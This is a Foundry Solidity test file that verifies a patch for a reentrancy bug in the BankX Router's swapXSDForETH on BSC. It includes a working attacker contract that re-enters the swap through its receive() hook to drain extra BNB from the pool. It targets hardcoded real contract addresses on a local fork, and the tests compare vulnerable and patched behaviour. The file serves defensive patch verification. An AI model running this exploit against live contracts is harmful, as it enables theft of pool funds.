// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.20;

import "forge-std/Test.sol";

// Patch verification for the BankX Router swapXSDForETH reentrancy (BSC, Feb 2025).
//
// The fix (patch/fix.diff): the Router's blockDelay modifier calls
// pid_controller.setPriceCheck(msg.sender) BEFORE the swap body (`_;`) instead of after
// it. The BNB refund inside swapXSDForETH can still call back into the caller, but a
// re-entrant swap then finds pricecheck == false and reverts with ROUTER:BLOCKDELAY.
//
// The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/contracts/UniswapFork/Router.sol) compiled with the on-chain contract's exact
// compiler settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is
// the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2025-02-BankX_exp --match-path test/BankX_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

interface IRouterLike {
    function swapXSDForETH(uint256 amountOut, uint256 amountInMax, uint256 deadline) external;
    function block_delay() external view returns (uint256);
}

interface IPoolLike {
    function getReserves() external view returns (uint112, uint112, uint32);
}

interface IPIDLike {
    function priceCheck() external;
    function lastPriceCheck(address) external view returns (uint256 lastpricecheck, bool pricecheck);
    function internal_cooldown() external view returns (uint256);
}

address constant ROUTER = 0xaaDAE9117dF8b5d584378a41a105CC4862A16E99;
address constant XSD = 0x39400E67820c88A9D67F4F9c1fbf86f3D688e9F6;
address constant WBNB = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
address constant POOL = 0x8A4e0e2A778dF8cE4EA5D5108FFfE690CC9Ae07a;
address constant PID = 0xF441252DE7972B269cE954d82bE8b127a815Ecfb;

/// The attack from test/BankX_exp.sol (inline there), moved into its own contract so it
/// can run against both versions. Same amounts, same re-entry, same final checks.
contract BankXAttacker {
    uint256 public reenterCount;
    uint256 constant MAX_REENTER = 3;
    bool attacking;
    uint256 amountOutPrimary = 5 ether;
    bytes public lastReentryError;

    function prepare() external {
        IERC20Like(XSD).approve(ROUTER, type(uint256).max);
        IPIDLike(PID).priceCheck();
    }

    function run() external {
        _swap();
        require(reenterCount > 0, "reentrancy did not fire");
        require(address(this).balance > amountOutPrimary, "did not over-extract BNB via reentrancy");
    }

    /// The same attack without the two final profit checks, so a test can look at the
    /// state a re-entry leaves behind instead of only at the outer revert.
    function runNoCheck() external {
        _swap();
    }

    function _swap() internal {
        uint256 amountInMax = 200_000 ether;
        attacking = true;
        IRouterLike(ROUTER).swapXSDForETH(amountOutPrimary, amountInMax, block.timestamp + 100);
        attacking = false;
    }

    receive() external payable {
        if (!attacking || reenterCount >= MAX_REENTER) return;
        reenterCount++;
        // Reenter before the outer call finishes.
        try IRouterLike(ROUTER).swapXSDForETH(2 ether, 200_000 ether, block.timestamp + 100) {}
        catch (bytes memory err) {
            lastReentryError = err;
        }
    }
}

contract BankXPatchTest is Test {
    uint256 constant ATTACK_BLOCK = 46_433_152;
    uint256 constant FORK_BLOCK = ATTACK_BLOCK - 1;
    uint256 constant SEED = 500_000 ether;
    string constant PATCHED_RUNTIME = "patch/runtime/0xaadae9117df8b5d584378a41a105cc4862a16e99.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", FORK_BLOCK);
        vm.label(ROUTER, "BankXRouter");
        vm.label(XSD, "XSD");
        vm.label(POOL, "XSDWETH");
        vm.label(PID, "PID");
    }

    function _applyPatch() internal {
        vm.etch(ROUTER, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Same preparation as test/BankX_exp.sol: seed XSD, priceCheck, wait block_delay.
    function _prepare(BankXAttacker a) internal {
        deal(XSD, address(a), SEED);
        a.prepare();
        uint256 delay = IRouterLike(ROUTER).block_delay();
        vm.roll(block.number + delay);
        vm.warp(block.timestamp + delay * 3);
    }

    function _poolWeth() internal view returns (uint256 r1) {
        (, uint112 w,) = IPoolLike(POOL).getReserves();
        r1 = w;
    }

    /// Control: on the original Router the refund re-enters and a second swap goes through.
    function test_vulnerable_reentrantSwapOverExtracts() public {
        BankXAttacker a = new BankXAttacker();
        _prepare(a);
        uint256 poolWethBefore = _poolWeth();

        a.run();

        uint256 xsdSpent = SEED - IERC20Like(XSD).balanceOf(address(a));
        emit log_named_decimal_uint("vulnerable: attacker BNB", address(a).balance, 18);
        emit log_named_decimal_uint("vulnerable: attacker XSD spent", xsdSpent, 18);
        emit log_named_uint("vulnerable: reenterCount", a.reenterCount());
        emit log_named_decimal_uint("vulnerable: pool WBNB out", poolWethBefore - _poolWeth(), 18);
        assertEq(address(a).balance, 7 ether, "5 BNB primary + 2 BNB from the re-entrant swap");
        assertEq(xsdSpent, 400_000 ether, "two swaps in one price check");
        assertEq(poolWethBefore - _poolWeth(), 7 ether, "pool paid out for both swaps");
    }

    /// Patched Router: the same attack reverts and the pool pays nothing.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        BankXAttacker a = new BankXAttacker();
        _prepare(a);
        uint256 poolWethBefore = _poolWeth();
        uint256 routerBnbBefore = ROUTER.balance;

        vm.expectRevert(bytes("did not over-extract BNB via reentrancy"));
        a.run();

        emit log_named_decimal_uint("patched: attacker BNB", address(a).balance, 18);
        emit log_named_decimal_uint("patched: attacker XSD", IERC20Like(XSD).balanceOf(address(a)), 18);
        assertEq(address(a).balance, 0, "no BNB extracted");
        assertEq(IERC20Like(XSD).balanceOf(address(a)), SEED, "attack rolled back");
        assertEq(_poolWeth(), poolWethBefore, "pool WBNB reserve untouched");
        assertEq(ROUTER.balance, routerBnbBefore);
    }

    /// Patched Router, attacker without its final checks: the outer swap is allowed (it is
    /// the one swap the price check buys), the re-entrant one fails with ROUTER:BLOCKDELAY.
    function test_patched_reentrantSwapRefused() public {
        _applyPatch();
        BankXAttacker p = new BankXAttacker();
        _prepare(p);
        uint256 poolWethBefore = _poolWeth();

        p.runNoCheck();

        uint256 xsdSpent = SEED - IERC20Like(XSD).balanceOf(address(p));
        emit log_named_decimal_uint("patched probe: attacker BNB", address(p).balance, 18);
        emit log_named_decimal_uint("patched probe: XSD spent", xsdSpent, 18);
        assertEq(p.reenterCount(), 1, "receive() tried to re-enter once");
        assertEq(
            keccak256(p.lastReentryError()),
            keccak256(abi.encodeWithSignature("Error(string)", "ROUTER:BLOCKDELAY")),
            "re-entrant swap refused by blockDelay"
        );
        assertEq(address(p).balance, 5 ether, "only the outer swap paid out");
        assertEq(xsdSpent, 200_000 ether, "only one swap's XSD pulled");
        assertEq(poolWethBefore - _poolWeth(), 5 ether);
    }

    /// The patch keeps the swap working for an honest user: priceCheck, wait, swap, and one
    /// price check still buys exactly one swap.
    function test_patched_honestSwapStillWorks() public {
        _applyPatch();
        address alice = makeAddr("alice");
        deal(XSD, alice, 100_000 ether);

        vm.startPrank(alice);
        IERC20Like(XSD).approve(ROUTER, type(uint256).max);
        IPIDLike(PID).priceCheck();
        vm.stopPrank();
        uint256 delay = IRouterLike(ROUTER).block_delay();
        vm.roll(block.number + delay);
        vm.warp(block.timestamp + delay * 3);

        (uint112 rX, uint112 rW,) = IPoolLike(POOL).getReserves();
        uint256 out = 1 ether;
        uint256 inMax = (out * rX) / (rW - out) + 1 ether; // enough to keep the pool's K check
        uint256 xsdBefore = IERC20Like(XSD).balanceOf(alice);

        vm.prank(alice);
        IRouterLike(ROUTER).swapXSDForETH(out, inMax, block.timestamp + 100);

        assertEq(alice.balance, out, "alice received 1 BNB");
        assertEq(xsdBefore - IERC20Like(XSD).balanceOf(alice), inMax, "alice paid amountInMax XSD");
        (, bool pc) = IPIDLike(PID).lastPriceCheck(alice);
        assertFalse(pc, "price check consumed");

        // A second swap needs a new price check, exactly as before the patch.
        vm.prank(alice);
        vm.expectRevert(bytes("ROUTER:BLOCKDELAY"));
        IRouterLike(ROUTER).swapXSDForETH(out, inMax, block.timestamp + 100);

        vm.warp(block.timestamp + IPIDLike(PID).internal_cooldown());
        vm.prank(alice);
        IPIDLike(PID).priceCheck();
        vm.roll(block.number + delay);
        (rX, rW,) = IPoolLike(POOL).getReserves();
        inMax = (out * rX) / (rW - out) + 1 ether;
        vm.prank(alice);
        IRouterLike(ROUTER).swapXSDForETH(out, inMax, block.timestamp + 100);
        assertEq(alice.balance, 2 * out, "second swap after a new price check works");
    }
}
